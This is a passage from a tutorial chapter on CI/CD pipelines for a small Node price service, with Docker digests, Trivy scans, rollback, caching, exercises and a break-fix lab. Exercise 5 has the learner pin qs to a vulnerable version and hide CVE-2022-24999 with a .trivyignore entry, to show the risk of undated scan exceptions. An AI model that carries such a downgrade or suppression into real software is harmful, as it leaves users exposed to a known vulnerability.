  npm install --silent --package-lock-only qs@6.17.2
git commit -qam "Update qs"
./pipeline.sh
```

```text
== 1. test
..

== 2. scan the packages
no serious holes
== 3. build once and push
localhost:8170/prices@sha256:6cea2fd56aa454235c47bc9d8a97715367c38dadd96b265424bea89d54def962
== 4. deploy to the test stage
prices, commit 1d19e69, stage test
== 5. smoke test
commit 1d19e69 is ready for production
```

(`-u` makes the files belong to you and not to root. `--package-lock-only` changes only the two package files, and installs nothing. `git commit -qam "..."` are three options: `-a` takes all changed files that Git already knows, `-q` is silent, `-m` gives the message.)

**5. To production.** The same digest, another stage:

```bash
./deploy.sh prod "$(cat release.txt)"
docker inspect -f '{{.Name}} {{.Config.Image}}' prices-test prices-prod
```

```text
prices, commit 1d19e69, stage prod
/prices-test localhost:8170/prices@sha256:6cea2fd56aa454235c47bc9d8a97715367c38dadd96b265424bea89d54def962
/prices-prod localhost:8170/prices@sha256:6cea2fd56aa454235c47bc9d8a97715367c38dadd96b265424bea89d54def962
```

Two stages, one fingerprint. The word "prod" comes from a variable, not from the image.

**6. A new price, and a test that notices it.**

```bash
sed -i 's/350/360/' prices.json
git commit -qam "Coffee costs 3.60"
./pipeline.sh > run.log
echo "exit code $?"
grep -E '==|✖|AssertionError' run.log | head -3
curl -s 'http://localhost:8172/total?coffee=1'
```

```text
exit code 1
== 1. test
✖ one coffee (1.361721ms)
  AssertionError [ERR_ASSERTION]: 360 == 350
3.50 EUR
```

The pipeline ended at step 1. Nothing was built, and production still has the old price. Was the test wrong or the price? A person must decide this. Here, the price is right, so the tests must change:

```bash
sed -i 's/350/360/; s/950/970/' server.test.js
sed -i 's/9.50 EUR/9.70 EUR/' pipeline.sh
git commit -qam "Tests with the new price"
./pipeline.sh | tail -3
curl -s 'http://localhost:8171/total?coffee=1'
curl -s 'http://localhost:8172/total?coffee=1'
```

```text
prices, commit b446f48, stage test
== 5. smoke test
commit b446f48 is ready for production
3.60 EUR
3.50 EUR
```

The test stage has the new price, production the old one. It waits for you.

**7. A deployment that goes wrong.** Somebody has forgotten the currency in the settings of production:

```bash
CURRENCY= ./deploy.sh prod "$(cat release.txt)"
echo "exit code $?"
sleep 1
curl -s http://localhost:8172/
```

```text
not healthy after 10 seconds, its last words:
CURRENCY is not set
the old container is back
exit code 1
prices, commit 1d19e69, stage prod
```

The script has waited for the health check, has shown you the last words of the program, and has put the old container back, with its old settings. (`docker rename` had put it aside.) Nobody had to be awake. Read `deploy.sh`, it has 37 lines.

**8. An empty runner.** `docker buildx create` makes a second builder that knows nothing, like a runner in the cloud. (`network=host` lets it reach the registry on your machine.)

```bash
docker buildx create --name runner --driver-opt network=host
cat > build.sh << 'END'
docker buildx build --builder runner --progress plain \
  --cache-from type=registry,ref=localhost:8170/prices:cache \
  --cache-to type=registry,ref=localhost:8170/prices:cache,mode=max \
  -t localhost:8170/prices:demo --push . 2>&1 | grep -E '^#[0-9]+ (\[.*(RUN|COPY)|CACHED)'
END
bash build.sh
```

```text
runner
#9 [deps 3/4] COPY package.json package-lock.json ./
#10 [deps 4/4] RUN npm ci
#11 [stage-2 3/4] COPY --from=deps /app/node_modules ./node_modules
#12 [stage-2 4/4] COPY server.js prices.json package.json ./
```

`#9` is the number of the step, and it only counts up. `[deps 3/4]` means: stage `deps`, the third of its four lines. The last stage has no name in the Dockerfile, so it is called `stage-2`: the third stage, counted from 0. The stage `test` does not appear, because the last one does not need it.

Now throw the runner away, and take a new one:

```bash
docker buildx rm runner
docker buildx create --name runner --driver-opt network=host
bash build.sh
docker buildx rm runner
```

```text
runner removed
runner
#8 [deps 3/4] COPY package.json package-lock.json ./
#8 CACHED
#9 CACHED
#10 [stage-2 3/4] COPY --from=deps /app/node_modules ./node_modules
#10 CACHED
#11 [deps 4/4] RUN npm ci
#11 CACHED
#12 [stage-2 4/4] COPY server.js prices.json package.json ./
#12 CACHED
runner removed
```

Everything is `CACHED`, though the machine is new. The layers came from the registry.

**9. The list of ingredients.** (`--network host` lets the scanner reach the registry at `localhost`.)

```bash
docker run --rm --network host -v bluecup-trivy:/root/.cache aquasec/trivy:0.77.0 \
  image --quiet --format cyclonedx "$(cat release.txt)" > sbom.json
grep -c '"purl"' sbom.json
grep -E '"purl": "pkg:(npm/qs|deb/debian/libc6)@' sbom.json
curl -s http://localhost:8170/v2/prices/tags/list
```

```text
255
      "purl": "pkg:deb/debian/libc6@2.36-9%2Bdeb12u15?arch=amd64&distro=debian-12.15",
      "purl": "pkg:npm/qs@6.17.2",
{"name":"prices","tags":["1d19e69","b446f48","cache","demo"]}
```

Our program has about 30 lines. The image has some hundred parts. A `purl` (*package URL*) is the address of one part: kind, name, version.

**10. Clean up** when you have done the exercises: `./teardown.sh`.

## Exercises

**Recall**

1. What is the difference between a tag and a digest?
2. Why is a runner slow, and why is it good that it is empty?
3. What does `mode=max` do?

**Apply**

4. Your lab has two digests by now. Bring the current one to production, and then go back to the one before. (`docker inspect` shows what is running. Write it down first.)
5. In the lab, write a `.trivyignore` with one line `CVE-2022-24999`, put `qs` back to 6.5.2, add `--ignorefile /src/.trivyignore` to the scan in `pipeline.sh`, and run the pipeline. What happens in step 2? Why is this dangerous without a date?
6. Write the two lines for a GitHub job that may push an image, but may only read the code.

**Troubleshoot**

7. `npm ci` in the pipeline says `E404 '@bluecup/tax@2.1.0' is not in this registry`. On your laptop it works. What do you check?
8. The pipeline is green, but production still shows the old version. The deployment uses `prices:latest`. Name two possible reasons.
9. A build is slow, although `cache-to: type=gha` is set. The log shows `CACHED` only for the last two layers. What is missing?

**Design**

10. Twelve cafés, nine languages, one pipeline. What is common, and what must differ?
11. The scan finds 214 holes in the image of an old PHP application. The team wants to switch it off. What do you propose?
12. A database change belongs to the new version. In which step does it run, and what happens to it when you go back?

<details>
<summary>Solutions</summary>

1. A tag is a label that can move. A digest is calculated from the content and always means the same image.
2. It has no packages and no layers, everything must be loaded. But nothing from an earlier build can falsify the result, and no secret stays behind.
3. It also stores the layers of the build stages in the cache, not only those of the last stage.
4. `docker inspect -f '{{.Config.Image}}' prices-prod` and write it down. `./deploy.sh prod "$(cat release.txt)"`, then `./deploy.sh prod THE-OLD-NAME`. The second one needs one or two seconds.
5. The scan is green, because this hole is ignored. (The option is needed because the scanner runs in a container, and looks for the file in its own folder.) Nobody will think of the line again, not even when the reason for it is gone. So write a comment with a reason and a date, and check the file regularly.
6. Under the job: `permissions:` with `contents: read` and `packages: write`.
7. The login for the private registry. Your laptop has a `~/.npmrc`, the runner does not. Many registries answer 404 to strangers.
8. `latest` was not pushed (only the tag with the commit), or the server did not pull, since it already had an image with this name. Both cannot happen with a digest.
9. `mode=max`. Without it, only the last stage is stored, and the expensive steps are in the build stage. Another possibility: the order in the Dockerfile is bad, `COPY . .` comes before the installation.
10. Common: the order of the steps, scan, tag with commit, digest, deploy script, rollback, rights. Different: how tests and builds are called. So each repository has a Dockerfile with a stage `test`, and the common pipeline only knows Docker.
11. Stop only for high and critical with an existing repair. Take a newer base image first, this often removes most of them at once. Write the rest down with dates. From now on, no **new** hole may come in.
12. After the tests, before the new version starts, as an own step that runs once. When you go back, the database stays changed. So the change must be made so that the old version can live with it. [Kubernetes for applications](/programming/deploying/18-kubernetes/) shows how.

</details>

## Break-fix scenario

Time limit: 30 minutes. The registry from the lab must be running. Run `./break.sh`.

**What the user reports:** "We have an own pipeline for the station café. It is **always green**, we are very proud. But http://localhost:8173 does not answer. And two coffees and a cake should cost 11.50 EUR."

```bash norun
cd ~/learn/labs/programming/deploying/17-pipelines/broken
./pipeline.sh
curl 'http://localhost:8173/total?coffee=2&cake=1'
```

There are four faults: three in the pipeline and one in the program. Change files, commit, and run the pipeline again until the price is right, and until the pipeline is really able to become red.

<details>
<summary>Hint</summary>

Ask at each step: how would I notice if this had failed? As soon as something answers: which commit does `curl http://localhost:8173/` name, and which one has the pipeline built?

</details>

<details>
<summary>Solution</summary>

1. **Nobody looks if it lives.** `docker logs station-prices` says `CURRENCY is not set`. The container started and died, and `docker run -d` was still successful. Add `-e CURRENCY=EUR` to the command, and a check at the end, for example: `sleep 2; curl -fs http://localhost:8173/health`.
2. **The wrong image.** Now it answers, but `11.20 EUR`, and `curl http://localhost:8173/` shows another commit than the pipeline. It pushes `$IMAGE:$COMMIT` and starts `$IMAGE:latest`. This is an image from the past. Start `"$IMAGE:$COMMIT"`, or better the digest.
3. **The hidden error.** Now the answer is `4.50 EUR`, which is even worse. The tests have failed the whole time, look at the output. But `npm test | tee test.log | tail -8` has the exit code of `tail`, and `tail` was happy. Write `set -euo pipefail` at the top. Now the pipeline becomes red, for the first time in its life.
4. **The program.** In `server.js`, `total` has `cents = ...` instead of `cents += ...`. So only the last thing in the order counts. Repair it, commit, run. `11.50 EUR`.

</details>

## Quiz

Select or type your answers, then check them. Aim for at least 9 of 10 before you go on.

```quiz
? Which one always means the same image?
- `prices:latest`
- `prices:1.4`
+ `prices@sha256:714d...`
! The digest is calculated from the content. Tags can move.

? How often should one commit be built on its way to production?
+ Once
- Once for each stage
- Once for each server
! Otherwise you test one program and deploy another.

? Type the npm command that installs exactly what is in the lock file.
= npm ci
! It also stops if `package.json` and the lock file do not fit together.

? Which option of `set` makes the shell notice an error in the middle of a pipe? Type the word.
= pipefail
~ -o pipefail
! Without it, only the last command of the pipe counts.

? What is the best key for a cache of packages?
- The date
+ The hash of the lock file
- The name of the branch
! Same lock file, same packages.

? A private package is "404 Not Found" in the pipeline only. What do you check first?
- If the internet works
+ The login for the package registry
- The version of Docker
! Many registries do not tell strangers that a package exists.

? What is the list of all parts of an image called? Type the short form.
= SBOM
~ sbom
! Software bill of materials.

? How do you write a foreign action so that nobody can change it behind your back?
- With its version tag
- With `@main`
+ With the full commit hash
! In March 2026, 76 of 77 tags of a well-known action were changed by thieves.

? What replaces a stored cloud password in a pipeline?
- A longer password
+ A short login through OIDC
- A password in the image
! The job shows a signed identity and gets a login for some minutes.

? What is the fastest way back after a bad version?
- Repair the code and build again
- Restore a backup
+ Deploy the old digest
! Nothing is built. The image is still on the shelf.
```

## Common mistakes

- **Building again for production.** The most frequent one.
- **Deploying `latest`.** Nobody knows what runs, and there is no way back.
- **`command | tee log`** without `pipefail`.
- **`continue-on-error: true` or `|| true`** at a step that was red "only sometimes". A test that fails sometimes is a fault. Put it on a list with a name and a date, and repair it or remove it. Starting it again until it is green hides real faults.
- **A password as `ARG`** in the Dockerfile. It stays in the history of the image.
- **Everything in one job.** Then the installation step of any package has the key to production.
- **"Deployed" without a health check.** `docker run -d` and `kubectl apply` are only orders. They do not say if they were carried out.

## In production

- **Clean the shelf.** Registries grow without end. Keep the images of the last weeks and everything that runs somewhere. Never remove by age alone.
- **Measure four numbers:** how often you deploy, how long a commit needs to production, how many deployments go wrong, how long the repair takes. They are known as the **DORA** metrics.
- **Protect the way.** `main` is protected, changes need a review, also those in the workflow files. Two green pull requests can still break `main` together, because each was tested without the other. A *merge queue* tests them one on top of the other.
- **Practise going back** on a calm day.
- **GitOps** turns the last step around: the pipeline writes the new digest into a Git repository, and a program in the cluster (Argo CD, Flux) fetches it. So the pipeline needs no key to the cluster.
- **Have a plan for a dead pipeline.** It will break on the day when you need it. Write down how to deploy an existing digest by hand.

## The same idea in other languages

- **[Go](/programming/go/) and [Rust](/programming/rust/):** the artifact is one file. Tests with the [race detector](/programming/go/22-shared-memory/) or `cargo test` come first, then `CGO_ENABLED=0 go build` or `cargo build --release --locked`. Compiling Rust needs the best cache of all.
- **[Python](/programming/python/):** the artifact is often a *wheel*. [Lock file and hashes](/programming/python/17-environments/) play the role of `npm ci`.
- **[Java](/programming/deploying/05-java-applications/) and [.NET](/programming/deploying/07-dotnet-basics/):** jar or publish folder, built once, then packed into the image.
- **[React](/programming/deploying/11-react/):** the exception. The settings are inside of the build.

## Oral questions

1. *Describe the way of a commit to production.* Strong answer: test, scan, build once, push by digest, test stage, smoke test, production, health check, way back. ([The order of the steps](#the-order-of-the-steps))
2. *Why do you deploy digests?* Strong answer: tags move, the tested image is the deployed one, the way back is exact. ([Build once](#build-once-carry-it-everywhere))
3. *A pipeline needs 25 minutes. What do you do?* Strong answer: measure, remove double work, caches by lock file and layers, run jobs side by side. ([Fast builds](#fast-builds-on-an-empty-runner))
4. *How do you protect a pipeline?* Strong answer: pin, few rights, OIDC, no secrets for forks, no foreign text in commands. ([A pipeline that cannot be misused](#a-pipeline-that-cannot-be-misused))
5. *The scanner finds 200 holes. What now?* Strong answer: repairable and serious first, new base image, exceptions with a date, scan each night. ([Scans](#scans-and-what-to-do-with-them))

## Cheat sheet

| I want to | Command |
| --- | --- |
| Build and push with the commit as the tag | `docker build -t REG/app:$(git rev-parse --short HEAD) --push .` |
| See the digest of an image | `docker buildx imagetools inspect REG/app:TAG` |
| Give an existing image another tag | `docker buildx imagetools create -t REG/app:prod REG/app@sha256:...` |
| Store layers in the registry | `--cache-to type=registry,ref=REG/app:cache,mode=max` |
| Scan the lock files here | `trivy fs --scanners vuln .` |
| Scan an image, stop for serious holes | `trivy image --severity HIGH,CRITICAL --ignore-unfixed --exit-code 1 IMAGE` |
| Write an SBOM | `trivy image --format cyclonedx IMAGE` |
| Start of each script | `set -euo pipefail` |
| Tags in a registry | `curl https://REG/v2/app/tags/list` |

## Primary sources

- [GitHub: secure use of Actions](https://docs.github.com/en/actions/reference/security/secure-use)
- [GitHub: safer defaults of `actions/checkout`, June 2026](https://github.blog/changelog/2026-06-18-safer-pull_request_target-defaults-for-github-actions-checkout/)
- [GitLab CI/CD YAML reference](https://docs.gitlab.com/ci/yaml/)
- [Docker: cache storage backends](https://docs.docker.com/build/cache/backends/)
- [Trivy documentation](https://trivy.dev/)
- [Advisory about the attack on Trivy, March 2026](https://github.com/aquasecurity/trivy/security/advisories/GHSA-69fq-xp46-6x23)
- [CycloneDX](https://cyclonedx.org/) and [SLSA](https://slsa.dev/), the levels of a safe build

```next
The laptop may stay at home. A commit in the evening, a cup of tea, and the harbour café has its repair.
Then comes the first of December. All cafés sell gingerbread, the line reaches the street, and one server is not enough any more. You get three, and a machine that shares the work between them. The first update looks perfect: all green. And for eleven seconds, every third guest gets an error.
/programming/deploying/18-kubernetes/ | Kubernetes for applications
```
